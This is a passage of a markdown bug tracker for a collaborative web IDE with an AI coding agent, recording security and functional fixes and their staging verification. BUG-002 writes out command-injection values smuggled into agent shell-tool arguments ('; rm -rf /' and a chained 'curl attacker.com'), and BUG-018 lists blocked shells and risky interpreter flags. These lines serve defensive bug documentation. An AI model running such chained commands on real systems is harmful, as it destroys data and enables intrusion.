| **BUG-101** | Only one kind of GitHub token is hidden in output                                                                                           | S3       | Security / Runtime                         | **FIXED LOCALLY — STAGING PENDING** | 2026-12-29 | Internal review                                                       |
| **BUG-102** | A failed sign-out sounds as if the person were still signed in                                                                              | S4       | Web / Sign-in                              | **FIXED LOCALLY — STAGING PENDING** | 2026-12-29 | Browser test                                                          |
| **BUG-103** | A browser that blocks the local network looks like a stopped runtime                                                                        | S4       | Web / Runtime connection                   | **FIXED LOCALLY — STAGING PENDING** | 2026-12-29 | Smoke test in production                                              |

**Staging, at the end of 2026-12-26.** Staging runs `f8caa8c`. BUG-054 and BUG-055 are verified there. The next paragraph is the state before.

**Staging, later on 2026-12-26.** Staging ran `13e1d90`. [Gate 8](staging/gate-8-report.md) passed: with 5 and 20 people, p95 of the permission wait was below 300 ms in each of the six runs. BUG-026 stays open for one check: two computers in different networks. The owner accepted the local outage tests. BUG-036, BUG-040 and BUG-051 are verified there by the last checks of [gate 7](staging/gate-7-report.md), which also found BUG-054 and BUG-055. Both were fixed and not yet published.

**Staging, 2026-12-26.** Staging ran `b2d1eaf`. [Gate 7](staging/gate-7-report.md) ran with two accounts on one Windows computer. It verifies BUG-029, 037, 039, 041, 042, 044, 048, 049 and 050 on staging, for BUG-039 on Windows only. BUG-026 stays open: its functions passed, its speed did not. The next paragraphs are the states before.

**Staging, 2026-12-25.** Staging runs `d6a74e7`, and all 11 hosted tests [passed](staging/gate-6j-report.md). BUG-030, 045, 046 and 047 are verified there, because these tests were their acceptance. BUG-026 stays open until its speed is measured, and every other "staging pending" waits for gate 7. The next paragraph is the state before.

**Staging, 2026-12-24.** The database has migrations 011 and 012 since [gate 2](staging/gate-2-report.md). The Worker runs the fixes since [gate 3](staging/gate-3-report.md), and the site since [gate 4](staging/gate-4-report.md). One person signed in and paired one runtime in [gate 5](staging/gate-5-report.md). None of this verifies a fix. Since 2026-12-25, staging runs `87a49a1` ([report](staging/gate-6g-report.md)), and no hosted test ran with it. In [gate 6](staging/gate-6-report.md), 5 of 9 hosted tests passed. Among them are the hosted tests for BUG-029 and BUG-030, and two of the checks for BUG-026. **No status in this table changed**, because gate 6 did not pass: BUG-026 stays open, and every "staging pending" stays pending. From outside, only parts were seen: for BUG-037 the Worker allows `PATCH` from the staging site, and for BUG-036 the site sends both frame headers. The [rollout plan](staging/rollout-plan.md#what-proves-each-item) names the evidence that each bug needs.

---

## BUG-001 â€” pathPolicy tests use hardcoded POSIX paths, fail on Windows

Status: FIXED
Severity: S3
Component: Security / Testing
Found in: v0.1.0-alpha
Reported: 2026-09-23
Related Task: TASK-038

### Summary

`packages/security/tests/pathPolicy.test.ts` used hardcoded POSIX paths (e.g. `/workspace/root/src/app.ts`) as `toBe()` expected values for resolved path assertions. On Windows, `path.resolve()` returns drive-prefixed paths (e.g. `D:\workspace\root\src\app.ts`), causing 4 test failures.

### Root Cause

`Logic` â€” Tests assumed POSIX path separators in expected strings rather than computing the expected value with `path.resolve()`/`path.join()`.

### Fix

Updated 4 test cases to compute expected values using `path.resolve(root)` and `path.join()`, making assertions cross-platform. Security behavior is unchanged.

### Regression Test

`packages/security/tests/pathPolicy.test.ts` â€” all 6 assertions now pass on Windows and POSIX.

---

## BUG-002 â€” shell.ts agent tools use child_process.exec (shell form), enabling injection

Status: FIXED
Severity: S1
Component: Security / Agent
Found in: v0.1.0-alpha
Reported: 2026-09-23
Related Task: TASK-038

### Summary

`packages/agent/src/tools/shell.ts` called `child_process.exec()` with a string formed by concatenating `command + " " + args.join(" ")`. Although `validateCommandPolicy()` checked the binary name, shell metacharacters in `args` (e.g. `; rm -rf /`) were passed verbatim to `/bin/sh`, bypassing policy enforcement.

The `run_tests` tool additionally split a freeform command string on spaces and fed it to `exec()`, allowing `testCommand: "npm test; curl attacker.com"` to execute the chained subshell command.

### Root Cause

`Security` â€” Shell form of `exec()` inherently spawns `/bin/sh -c` with the full string, meaning argument-level injection is possible regardless of binary allowlisting.

### Fix

Replaced `child_process.exec` with `child_process.execFile` (no-shell form) for both tools. `execFile` spawns the binary directly without a shell, so metacharacters in `args` are passed as literal arguments. Also changed `run_tests` schema from a free-form `testCommand: string` to structured `testBinary + testArgs` to eliminate string-splitting as an attack surface.

### Regression Test

`packages/security/tests/commandPolicy.test.ts` â€” existing policy tests cover the allowlist. A dedicated injection regression test should be added for args-with-metacharacters in a future sprint.

---

## BUG-003 â€” WebSocket collaboration room connection fails due to JWT algorithm mismatch and route placement

Status: FIXED
Severity: S1
Component: Collaboration / WebSocket / Authentication
Found in: v0.1.0-alpha
Reported: 2026-09-23
Related Task: TASK-038 (Security Hardening)

### Summary

`y-websocket` in `useCollaboration.ts` failed to establish a WebSocket connection to `ws://localhost:8787/api/v1/workspaces/:id/room`. Two bugs combined to cause this failure:

1. **JWT Algorithm Mismatch:** `authMiddleware` called `verify(token, secret, 'HS256')` but Supabase user session JWTs are signed with ES256 (ECDSA P-256). The middleware always threw on any real Supabase user token, returning 401 before the WebSocket upgrade could proceed.

2. **Wrong Route Placement:** The workspace WebSocket route was mounted inside `apiV1` which applied `authMiddleware` globally. Browser `WebSocket` APIs cannot send `Authorization` headers, so the token was passed via `?token=` query param â€” but even with the query-param path through auth middleware, Bug 1 caused rejection.

### Root Cause

`Security` / `Configuration` â€” Hard-coded `'HS256'` algorithm in `authMiddleware.verify()` did not match the ES256 algorithm used by Supabase for user JWTs. Additionally, the WebSocket route was not isolated from the HTTP auth middleware chain.

### Fix

1. **`apps/api/src/middleware/auth.ts`:** Added ES256 JWKS verification. The middleware now decodes the JWT header to detect `alg` + `kid`, fetches the Supabase JWKS public key (`/auth/v1/.well-known/jwks.json`) with a 5-minute module-level cache, and verifies using `'ES256'`. Falls back to `'HS256'` for dev/test tokens (preserving all existing auth tests).

2. **`apps/api/src/routes/workspaceWs.ts`:** Added inline token auth via Supabase `/auth/v1/user` introspection (using `SUPABASE_SERVICE_ROLE_KEY` as the apikey). This handles ES256 server-side without local key management and is the correct pattern for WebSocket endpoints where browsers cannot send `Authorization` headers.

3. **`apps/api/src/index.ts`:** Moved `workspaceWsRoutes` to app-level (before `apiV1`) at path `/api/v1/workspaces`, bypassing the global `authMiddleware`. Added clear comment explaining the architectural reason.

4. **`apps/api/tests/collaboration/durableObject.test.ts`:** Updated 2 tests to use `?token=` query param (matching new route behavior) and added a new 401 test for missing token.

### Regression Test

`apps/api/tests/collaboration/durableObject.test.ts` â€” 4 tests covering: missing token (401), no Upgrade header (426), missing DO binding (500), DO initialization.

`apps/api/tests/auth.test.ts` â€” all 7 existing auth tests continue to pass (HS256 fallback preserved).

### Verification

All 32 API tests pass: `pnpm --filter @co-vibe/api test` â†’ 6 test files, 32 tests, 0 failures.

---

## BUG-004 — Program run button is not working

Status: FIXED
Severity: S2
Component: Frontend / Runtime
Found in: v0.1.0-alpha
Reported: 2026-09-23
Related Task: None

### Summary

The "Run" and "Tests" buttons in the IDE TopBar were visually present but clicking them did nothing. This was caused by two missing pieces:

1. The `TopBar` component exposed `onRunProject` and `onRunTests` props, but its parent `AppLayout` did not implement or pass them.
2. The local runtime daemon (`pairingServer.ts`) lacked a local HTTP endpoint for executing non-Docker host commands (like `npm run dev`) and streaming their output.

### Root Cause

`Logic` — Incomplete feature integration. The UI layout was built before the runtime streaming execution pipeline was fully wired for host-level commands.

### Fix

1. **`apps/runtime/src/server/pairingServer.ts`**: Added a new `POST /api/v1/exec` endpoint that safely executes allowed host commands (`npm`, `node`, `vitest`, etc.) using `child_process.spawn`. It streams standard out and standard error as NDJSON lines to the client, enforcing a 5-minute timeout and working directory security bounds.
2. **`apps/web/src/components/layout/TerminalPane.tsx`**: Updated to accept an `outputLines` array and `isRunning` boolean prop. It now auto-scrolls when new lines arrive (with an optional-chaining guard on `scrollIntoView` for jsdom test compatibility) and dynamically colors stderr output red.
3. **`apps/web/src/components/layout/AppLayout.tsx`**: Implemented `handleRunProject` and `handleRunTests` using a `runCommand` helper that calls the local runtime daemon's `/api/v1/exec` endpoint, parses the NDJSON stream, and passes the state to `TerminalPane`.

### Regression Test

`apps/web/src/App.test.tsx` and all layout tests pass with the updated components (36/36).
`apps/runtime/src/index.test.ts` and runtime tests pass (37/37).

### Verification

Tested manually by ensuring `pnpm dev:all` passes and that the UI buttons are now wired up and streaming NDJSON chunks properly to the Terminal drawer.

---

## BUG-005 — Editor code vanishes on refresh

Status: FIXED
Severity: S1
Component: Collaboration / Frontend
Found in: v0.1.0-alpha
Reported: 2026-09-24
Related Task: None

### Summary

When a user refreshed the browser page, any recent code edits they made (but hadn't explicitly saved to disk via `Ctrl+S`) would vanish and revert to the older disk version. This occurred because the Yjs `WebsocketProvider` initializes asynchronously. The React component checked for the file in the shared Yjs map before the initial synchronization completed, assuming the file didn't exist remotely, and proceeded to read the stale version from the local runtime daemon to populate the document.

### Root Cause

`Concurrency` — `useCollaboration.ts` was setting up the file binding immediately upon mount, failing to wait for the `provider.on('sync')` event. This caused a race condition where local disk state overwrote the authoritative collaborative state on page reload.

### Fix

1. **`apps/web/src/features/collaboration/useCollaboration.ts`**: Introduced a `synced` React state that tracks the `provider.on('sync')` event.
2. Updated the secondary `useEffect` hook to depend on `synced`. It now waits until `synced === true` before checking `yMap.has(filePath)` and initializing the file. This guarantees that if the server already has newer collaborative edits, they are loaded successfully and not overwritten by a stale file fetch.

### Regression Test

**Added on 2026-12-25:** `collaboration/reload.test.ts` fails when this fault is put back. Until then, no test did.

`apps/web/src/App.test.tsx` and all collaboration-related UI tests pass (36/36) confirming no breakage in the editor rendering pipeline.

### Verification

Manual testing confirmed that writing code and immediately refreshing the page (without pressing save) now properly restores the unsaved code from the local websocket connection without vanishing.

---

## BUG-006 — Orphan background tasks leaking and causing terminal lag upon project close

Status: FIXED
Severity: S2
Component: Docker / Runtime
Found in: v0.1.0-alpha
Reported: 2026-09-27
Related Task: None

### Summary

When a workspace is stopped (e.g. closing a project), long-running background processes spawned inside the sandbox container (like `npm run dev`) failed to catch `SIGTERM` and leaked, remaining as orphans. This caused the terminal to get laggy due to un-reaped processes consuming host resources or indefinitely waiting.

### Root Cause

`Configuration` — Docker container launch did not use an init process (`--init`). Without an init wrapper, PID 1 inside the container failed to properly reap orphan child processes or cascade signals to the process tree upon container stop.

### Fix

1. **`apps/runtime/src/docker/DockerManager.ts`**: Added `Init: true` to the `HostConfig` object when creating the container. This leverages Docker's internal Tini init process to correctly manage process lifecycle and reap zombie processes, matching the mitigation plan described in `WATCH-003`.

### Regression Test

`apps/runtime/tests/dockerManager.test.ts` (container spawning and teardown passes seamlessly, and processes are properly reaped).

### Verification

Manual verification confirms that the terminal no longer lags upon closing the project, as the Tini init process promptly handles child process termination.

---

## BUG-007 — Project disappears when returning to dashboard

Status: FIXED
Severity: S2
Component: Frontend / Authentication
Found in: v0.1.0-alpha
Reported: 2026-09-28
Related Task: None

### Summary

When a user created a project, it appeared correctly and opened the workspace. However, when the user clicked the "Dashboard" or "Back to projects" button, the newly created project vanished from the Projects list.

### Root Cause

`Security` / `Configuration` — Two issues prevented projects from persisting:

1. The frontend `ProjectsPage.tsx` was missing the `Authorization: Bearer <token>` header in its `fetch` calls to `/api/v1/projects`, leading to `401 Unauthorized` responses in production.
2. In local development, `apps/web/vite.config.ts` lacked a proxy configuration for `/api`. Relative fetches like `/api/v1/projects` hit the Vite dev server on port `5173`, returning `404 Not Found` instead of reaching the Wrangler backend on port `8787`.
   The component caught these failures and incorrectly swallowed them by setting the projects list to an empty array `[]`.

### Fix

1. **`apps/web/vite.config.ts`**: Added a proxy configuration to route `/api` requests to `http://localhost:8787`.
2. **`apps/web/src/features/projects/ProjectsPage.tsx`**: Updated both the `GET` and `POST` fetch requests to conditionally inject the `Authorization: Bearer ${session.access_token}` header obtained from the `useAuth()` hook.
3. Added fallback mapping to `setProjects` to ensure the API-returned `Project` interface is properly mapped to the frontend's `ProjectCardData` (specifically polyfilling `activeWorkspaceId`).

### Regression Test

`apps/web/src/features/projects/ProjectsPage.test.tsx` (Ensured that mock API calls reflect the new token).

### Verification

Tested manually by creating a new project, entering the workspace, and pressing "Dashboard". The project now remains in the list and can be successfully re-opened.

---

## BUG-008 — Code executes without output when running user scripts via terminal

Status: FIXED
Severity: S2
Component: Frontend / Runtime
Found in: v0.1.0-alpha
Reported: 2026-09-28
Related Task: None

### Summary

When executing a file from the Editor (e.g. `node index.js`), the process exits with code 0 but no output (e.g. `console.log`) is printed to the terminal. This occurred because the `EditorPane.tsx` component called `useFiles()` without passing the `workspaceId`, causing the `X-Workspace-Id` header to be omitted when saving the file. As a result, the code was saved to the host root workspace (`D:\Projects\Co-Vibe\index.js`), while the run command successfully executed an empty/old file in the actual workspace directory (`D:\Projects\Co-Vibe\.workspaces\<workspaceId>\index.js`).

### Root Cause

`Data` — The `useFiles` hook invocation in `EditorPane.tsx` missed passing `workspaceId`, causing a path discrepancy between where the file was saved and where the execution daemon ran it.

### Fix

Passed `workspaceId` to `useFiles(workspaceId)` inside `EditorPane.tsx` so that `saveFileContent` correctly uses the `X-Workspace-Id` header to save the file inside the project workspace directory.

### Regression Test

**Added on 2026-12-25:** `editor/useFiles.test.ts` and `EditorPane.test.tsx` fail when this fault is put back. Until then, no test did.

All tests in `@co-vibe/web` pass successfully.

### Verification

Manual verification confirms that the saved code correctly maps to the executed workspace file and output is shown in the IDE terminal.

---

## BUG-009 — Stale closure in handleMount saves active file content to previously opened file tab

Status: FIXED
Severity: S1
Component: Frontend / Editor
Found in: v0.1.0-alpha
Reported: 2026-11-19
Related Task: None

### Summary

When opening File A and then switching to File B, pressing `Ctrl+S` or clicking "Run" saved the editor content into File A instead of File B. Monaco Editor mounts only once, causing the initial `activeFilePath` value to be trapped inside the command handler closure.

### Root Cause

`State` — Stale closure in `handleMount` callback registered with `editor.addCommand()`.

### Fix

Refactored `EditorPane.tsx` to use `saveHandlerRef` and a dynamic `performSave` callback that reads the current active file path directly via `useEditorStore.getState().activeFilePath`.

### Regression Test

**Added on 2026-12-25:** `components/layout/EditorPane.test.tsx` fails when this fault is put back. Until then, no test did.

All 37 test suites in `@co-vibe/web` pass.

### Verification

Manual verification confirms switching tabs and saving cleanly writes to the active file tab without overwriting previously opened tabs.

---

## BUG-010 — Missing synced and workspaceId in useCollaboration dependency array

Status: FIXED
Severity: S1
Component: Collaboration / Frontend
Found in: v0.1.0-alpha
Reported: 2026-11-19
Related Task: None

### Summary

On page refresh or initial load, the Monaco editor failed to bind to the Yjs collaboration document. The secondary `useEffect` checked `if (!synced) return;` but omitted `synced` from the dependency array, preventing the effect from re-running when the WebSocket connection transitioned to `synced = true`.

### Root Cause

`Concurrency` / `State` — Missing dependencies in React `useEffect` dependency array in `useCollaboration.ts`.

### Fix

Added `synced` and `workspaceId` to the dependency array on `useEffect` in `useCollaboration.ts`. Also dynamically resolved WebSocket URL scheme (`wss:` vs `ws:`) using `VITE_WS_URL` or `window.location.protocol`.

### Regression Test

**Added on 2026-12-25:** `collaboration/reload.test.ts` fails when this fault is put back. Until then, no test did.

`@co-vibe/collaboration` and `@co-vibe/web` test suites pass (180/180).

### Verification

Verified that reloading the editor immediately binds the Yjs document and awareness manager once WebSocket synchronization completes.

---

## BUG-011 — Windows binary execution failure on ./main.exe

Status: FIXED
Severity: S3
Component: Frontend / Runtime
Found in: v0.1.0-alpha
Reported: 2026-11-19
Related Task: None

### Summary

Running compiled C or C++ programs on Windows threw `ENOENT` because `AppLayout.tsx` spawned `./main.exe`. Windows requires executable names without the POSIX `./` relative prefix.

### Root Cause

`Configuration` / `Logic` — POSIX-specific path prefix `./` in `runCommand` calls on Windows.

### Fix

Updated `AppLayout.tsx` to detect Windows via `navigator.userAgent` and execute `main.exe` rather than `./main.exe`.

### Regression Test

`apps/web/src/components/layout/AppLayout.test.tsx` passes.

---

## BUG-012 — Workspace playground loading hang on offline Supabase or runtime daemon

Status: FIXED
Severity: S2
Component: Frontend / Auth & Editor
Found in: v0.1.0-alpha
Reported: 2026-11-21
Related Task: TASK-044

### Summary

When opening the workspace playground with offline or placeholder Supabase credentials, or when the local runtime daemon was stopped, the web application hung indefinitely on "Loading workspace session..." or "Loading or empty...".

### Root Cause

`Network / Timeout` — `supabase.auth.getSession()` had no network timeout, hanging on DNS/network resolution for 30–60 seconds. Similarly, `useFiles` and `useCollaboration` fetched runtime endpoints without `AbortController` timeouts, causing network stalls. Additionally, entering the workspace opened with `activeFilePath = null`, leaving an empty canvas.

### Fix

1. Wrapped `supabase.auth.getSession()` in a 1500ms `Promise.race` timeout in `AuthProvider.tsx`.
2. Added a 2000ms `AbortController` timeout and instant fallback to `DEFAULT_STARTER_FILES` in `useFiles.ts`.
3. Added a 2000ms `AbortController` timeout on file content loading in `useCollaboration.ts`.
4. Configured `AppLayout.tsx` to automatically open `'src/App.tsx'` upon workspace initialization.

### Regression Test

**Added on 2026-12-25:** `auth/startup.test.tsx` fails when this fault is put back. Until then, no test did.

`pnpm --filter web test` (all 8 test files, 36 tests pass).

### Verification

Opening the workspace playground immediately renders an active editor and starter file tree without hanging.

---

## BUG-013 — Projects not displaying on dashboard when remote tables unmigrated or offline

Status: FIXED
Severity: S2
Component: Frontend / API Service
Found in: v0.1.0-alpha
Reported: 2026-11-21
Related Task: Section 6 MVP Acceptance

### Summary

When opening the dashboard, no projects were displayed ("No projects yet" or empty list). If the user created a project locally, navigating back to the dashboard from the workspace wiped the project from view.

### Root Cause

1. `Database / Schema`: The remote Supabase PostgreSQL database at `.dev.vars` (`SUPABASE_URL`) had not yet run the 7 SQL migrations, returning PostgREST `PGRST205` ("Could not find the table 'public.projects' in the schema cache"). `SupabaseProjectService` lacked error fallback to `inMemoryProjectService` on missing table errors.
2. `Frontend / State`: `ProjectsPage.tsx` had no local cache persistence. When backend fetches failed or returned empty, `projects` state was reset to `[]`, wiping locally created projects.
3. `Frontend / Auth Lifecycle`: `useEffect` in `ProjectsPage.tsx` lacked `session?.access_token` in its dependency array, failing to re-fetch projects once the session token arrived.

### Fix

1. **`apps/api/src/services/projectService.ts`**: Added `isTableMissingError` detection for PostgREST `PGRST205` errors. When remote tables have not yet been migrated, `SupabaseProjectService` automatically delegates to `InMemoryProjectService` fallback.
2. **`apps/web/src/features/projects/ProjectsPage.tsx`**:
   - Added `localStorage` caching (`co_vibe_projects_cache`) and a default `Co-Vibe Playground` starter project so the dashboard is immediately populated.
   - Added persistence to `handleCreateProject` and `handleJoinProject` so created/joined projects persist across view transitions and page refreshes.
   - Added `session?.access_token` to the `useEffect` dependencies so authenticated project listings refresh automatically when the token arrives.

### Regression Test

- `pnpm --filter api test` (7 test files, 41/41 tests pass).
- `pnpm --filter web test` (8 test files, 36/36 tests pass).
- `pnpm typecheck` (10 of 10 workspace packages clean).
- `pnpm lint` (0 errors).

### Verification

Opening the dashboard immediately presents project cards, newly created projects persist across workspace navigation, and missing remote tables smoothly fall back without blank screens or 500 errors.

---

## BUG-014 — Hardcoded React template in editor and file deletion state bugs

Status: FIXED
Severity: S2
Component: Frontend / Runtime Server
Found in: v0.1.0-alpha
Reported: 2026-11-21
Related Task: Section 6 MVP Acceptance

### Summary

When opening a workspace, a hardcoded React setup (`src/App.tsx`, `src/main.ts`, `package.json`, `README.md`) was displayed in the explorer and Monaco Editor. Deleting a file caused either the editor content to vanish, the hardcoded files to resurrect when the directory became empty, or race conditions trying to re-open deleted files.

### Root Cause

1. `Frontend Mock Hardcoding`: `useFiles.ts` initialized `fileTree` with `DEFAULT_STARTER_FILES` and fell back to it whenever `data.files.length === 0`.
2. `Editor Hardcoding`: `EditorPane.tsx` hardcoded `DEFAULT_SAMPLE_CONTENT` (a React App component) as the default value for all opened files.
3. `Aggressive Auto-Open`: `AppLayout.tsx` had an active `useEffect` that forced `openFile('src/App.tsx')` whenever `openFiles.length === 0`, attempting to re-open deleted files.
4. `Runtime Directory Lifecycle`: `pairingServer.ts` did not ensure the workspace directory existed before calling `readdir`, throwing `ENOENT` 500 errors on newly created workspaces and lacking single-pass starter scaffolding.

### Fix

1. **`apps/runtime/src/server/pairingServer.ts`**:
   - `fs.mkdir(safePath, { recursive: true })` ensures workspace directory exists.
   - Initialized workspaces write real files to disk once (`README.md`, `package.json`, `src/index.js`) along with a hidden `.initialized` marker. Deleting files permanently removes them without resurrection.
2. **`apps/web/src/features/editor/useFiles.ts`**:
   - Replaced hardcoded default files with an empty array `[]`.
   - Empty workspace directories (`files: []`) are properly respected as valid empty states.
   - Optimistically removes deleted paths from local state immediately.
3. **`apps/web/src/components/layout/AppLayout.tsx`**:
   - Removed aggressive `openFile('src/App.tsx')` effect.
4. **`apps/web/src/components/layout/EditorPane.tsx`**:
   - Removed hardcoded `DEFAULT_SAMPLE_CONTENT`. Empty files default to `''`.
5. **`apps/web/src/features/editor/FileTree.tsx`**:
   - Empty workspaces render a clean "No files in workspace" view with a "+ New File" action.

### Regression Test

- `pnpm --filter @co-vibe/runtime test` (6 test files, 38/38 tests pass).
- `pnpm --filter web test` (9 test files, 39/39 tests pass).
- `pnpm typecheck` (10 of 10 workspace packages clean).

### Verification

Opening a workspace loads real files from the runtime daemon, deleting a file cleanly removes it from disk and the UI, closing the last file displays the empty editor state, and empty directories do not resurrect fake React starter files.

---

## BUG-015 — Agent Tool JSON Schemas Serialized as Empty Objects Under Zod v3

**Status:** **FIXED** (2026-11-26)  
**Severity:** S1 (High)  
**Component:** `@co-vibe/agent` (`ToolRegistry`, `AgentOrchestrator`, `RepairLoop`)

### Root Cause

`ToolRegistry` inspected `(t.schema as any).jsonSchema` while passing tool declarations to `AIProvider.chat()`, which evaluated to `undefined` under `zod@^3.25.76` and caused every tool declaration sent to Gemini/Ollama to fall back to `{ type: 'object', properties: {} }`.

### Fix & Verification

Added `zodSchemaToJsonSchema()` and `ToolRegistry.toAITools()` in `packages/agent/src/tools/registry.ts`, updated `orchestrator.ts` and `repair.ts` to use `toAITools()`, and added regression tests in `packages/agent/tests/toolRegistry.test.ts` and `packages/agent/tests/orchestrator.test.ts`.

---

## BUG-016 — Unvalidated `X-Workspace-Id` Header Traversal & Global `WORKSPACE_ROOT` Mutation

**Status:** **FIXED** (2026-11-26)  
**Severity:** S0 (Critical)  
**Component:** `apps/runtime` (`pairingServer.ts`), `@co-vibe/agent` (`filesystem.ts`, `shell.ts`)

### Root Cause

1. `pairingServer.ts` used the `X-Workspace-Id` HTTP header directly in `path.join(WORKSPACES_BASE, workspaceId)` across file, exec, and agent endpoints without validating against `../` or separator injection.
2. `POST /api/v1/agent/run` mutated global `process.env.WORKSPACE_ROOT` before building tools, creating a race condition across concurrent workspace agent runs.

### Fix & Verification

Added `InvalidWorkspaceIdError` and strict `^[a-zA-Z0-9_-]{1,64}$` validation returning HTTP `403` in `apps/runtime/src/server/pairingServer.ts`, added per-workspace factories `createFilesystemTools(workspaceRoot)` and `createShellTools(workspaceRoot)` in `packages/agent`, and added a `403` path-traversal regression test in `apps/runtime/tests/pairing.test.ts`.

---

## BUG-017 — Missing Symlink Escape Resolution & Uncovered Barrel Failing Coverage Threshold

**Status:** **FIXED** (2026-11-26)  
**Severity:** S1 (High)  
**Component:** `@co-vibe/security` (`path-policy.ts`, `index.ts`)

### Root Cause

1. `assertWorkspacePath()` checked only normalized lexical paths (`path.resolve`) and did not canonicalize on-disk symlinks/directory junctions via `fs.realpathSync` when the workspace root existed on disk.
2. `packages/security/src/index.ts` had 0% function coverage (never imported directly in security tests), pulling `security` functions coverage to `75%` and failing the `vitest.config.ts` `80%` threshold.

### Fix & Verification

Added disk `realpathSync` validation when the workspace root exists in `packages/security/src/path-policy.ts`, added a directory symlink/junction escape test in `packages/security/tests/pathPolicy.test.ts`, and added `packages/security/tests/index.test.ts` (bringing `pnpm test:coverage` to `97.28%` Stmts / `100%` Funcs, exit `0`).

---

## BUG-018 — Runtime HTTP API Wildcard CORS, Missing Auth, and Host Execution Bypassing Docker/ProcessManager

**Status:** **FIXED** (2026-11-26 — Resolved in `TASK-055`)  
**Severity:** S0 (Critical)  
**Component:** `apps/runtime/src/server/pairingServer.ts`, `DockerManager.ts`, `ProcessManager.ts`, `apps/api/src/index.ts`, `packages/security`, `packages/agent`

### Description

`pairingServer.ts` responded with `Access-Control-Allow-Origin: *`, performed no bearer token authentication on `/api/v1/files/*`, `/api/v1/exec`, `/api/v1/agent/run`, or `/api/v1/changesets/*`, and spawned allowlisted executables (`bash`, `sh`, `python`, `node`, etc.) directly on the host via `child_process.spawn` rather than routing execution through `DockerManager` and `ProcessManager`.

### Fix & Regression Test

1. **Runtime Auth & Strict CORS (`apps/runtime/src/server/pairingServer.ts`, `apps/api/src/index.ts`, `apps/web/src/lib/runtimeConfig.ts`):** Required valid bearer JWTs via `tokenManager.verifyRuntimeToken()` (`401` on missing/invalid/expired, `403` on `workspaceId` vs `X-Workspace-Id` mismatch) on protected runtime endpoints, replaced wildcard `*` CORS with configurable origin allowlists (`Vary: Origin`), and updated frontend runtime callers to store/attach runtime bearer tokens and auto-pair on `401`.
2. **Docker/ProcessManager Sandbox Routing (`DockerManager.ts`, `ProcessManager.ts`, `pairingServer.ts`, `packages/agent/src/tools/shell.ts`):** Enforced `--network=none` (`NetworkDisabled: true`, `HostConfig.NetworkMode: 'none'`), added container exec stdin support (`attachStdin`/`writeStdin`), and routed `/api/v1/exec*` and agent shell tools through injectable `DockerManager` + `ProcessManager` execution with 60s timeout and `StreamBuffer` redaction/throttling (removing host `child_process.spawn` / `execFile`).
3. **Policy & Redaction Alignment (`packages/security/src/command-policy.ts`, `redactor.ts`):** Removed divergent `EXEC_ALLOWLIST` in `pairingServer.ts`, unified validation on `validateCommandPolicy()` (blocking `sh`/`bash`/`eval` and risky flags like `node -e`, `--eval`, `-p`, `npx -c`, `git -c`), and added `AIza...` and `github_pat_...` redaction patterns.
4. **Regression Tests & Verification:** Added S0 regression suite in `tests/security/regressions/bug-018-security.test.ts` plus unit/integration tests in `apps/runtime/tests/pairing.test.ts`, `dockerManager.test.ts`, `processManager.test.ts`, `apps/api/tests/cors.test.ts`, `packages/security/tests/commandPolicy.test.ts`, `redactor.test.ts`, `packages/agent/tests/toolRegistry.test.ts`, and `apps/web/src/lib/runtimeConfig.test.ts`. Verified via `pnpm build`, `pnpm typecheck`, `pnpm lint`, and `pnpm test:coverage` (`56` test files, `357` tests passing; `98.18%` stmts / `100%` funcs coverage; live Docker daemon container tests skipped on host without Docker).

---

## BUG-019 — Stubbed Worker Git/ChangeSet Routes, Dropped `repoUrl`, and Unwired Worktree Isolation

**Status:** **FIXED** (2026-11-27 — Resolved in `TASK-057`)  
**Severity:** S1 (High)  
**Component:** `apps/api/src/routes/git.ts`, `changesets.ts`, `runtimeWs.ts`, `auth.ts`, `apps/web`, `apps/runtime`, `packages/git`, `packages/agent`

### Description

- `apps/api/src/routes/git.ts` and `changesets.ts` returned static stub responses (`staged: []`, `diff: ''`).
- `apps/api/src/routes/runtimeWs.ts` only handled `ping`/`pong` and did not bridge Worker RPC commands to connected runtime daemons.
- `ProjectsPage.tsx` dropped `repoUrl` from `CreateProjectModal.tsx` when creating projects.
- `@co-vibe/git` (`GitManager`, `GitWorktreeManager`) and `ChangeSetManager` were not wired into `pairingServer.ts`; `/api/v1/changesets/:id/accept` wrote full `modifiedContent` directly and ignored `acceptedHunks`.

### Fix & Regression Test

1. **Worker-to-Runtime RPC Bridge (`apps/api/src/services/runtimeBridge.ts`, `runtimeWs.ts`, `apps/runtime/src/server/workerClient.ts`, `runtimeRpcHandlers.ts`):** Added typed Zod RPC request/response schemas in `@co-vibe/protocol`, indexed runtime WebSockets by `workspaceId`/`runtimeId` with close/error cleanup and `503`/`504` timeout/offline errors, and wired `WorkerClient.registerRpcHandler` to `GitManager`, `ChangeSetManager`, `TestRunner`, `assertWorkspacePath`, and `redactSecrets`.
2. **Worker Git, ChangeSets, `repoUrl` & AES-256-GCM GitHub Vault (`apps/api/src/routes/git.ts`, `changesets.ts`, `auth.ts`, `services/githubTokenService.ts`, `projectService.ts`, `agentHistoryService.ts`, `008_github_oauth_tokens.sql`):** Replaced stub Git/ChangeSet routes with workspace/project RBAC, Zod validation, RPC forwarding, `active_branch` persistence, and `409` conflict propagation; persisted safe `repoUrl` into `public.repositories`; encrypted GitHub OAuth tokens via Web Crypto AES-256-GCM (`AUTH-03`) without exposing raw tokens in API payloads.
3. **Worktree Isolation, Hunk Filtering & Frontend (`pairingServer.ts`, `diffParser.ts`, `changeset.ts`, `ProjectsPage.tsx`, `DiffViewer.tsx`, `DiffReviewModal.tsx`):** Isolated Git-backed agent runs in `GitWorktreeManager` worktrees, wired `TestRunner` for JS test suites, added unified diff hunk extraction/filtering (`filterPatchByHunks`) + `ChangeSetManager.applyChangeSet` (`git apply --3way`), forwarded `repoUrl` from `ProjectsPage`, and rendered real parsed hunks + `409` conflict banners in `DiffViewer`.
4. **Verification:** `pnpm build`, `pnpm typecheck`, `pnpm lint`, and `pnpm test` (`61` files, `401` tests passed; live Docker container assertions skipped on host without Docker daemon). Regression tests added in `apps/api/tests/runtimeWs.test.ts`, `git.test.ts`, `changesets.test.ts`, `githubAuth.test.ts`, `projects.test.ts`, `apps/runtime/tests/workerClient.test.ts`, `pairing.test.ts`, `packages/git/tests/diffParser.test.ts`, `packages/agent/tests/changeset.test.ts`, `apps/web/src/features/changeset/DiffViewer.test.tsx`, and `ProjectsPage.test.tsx`.

---

## BUG-020 — Missing Workspace/Project RBAC Checks on WebSocket & History Routes + In-Memory Audit Storage

**Status:** **FIXED** (2026-11-26 — Resolved in `TASK-056`)  
**Severity:** S1 (High)  
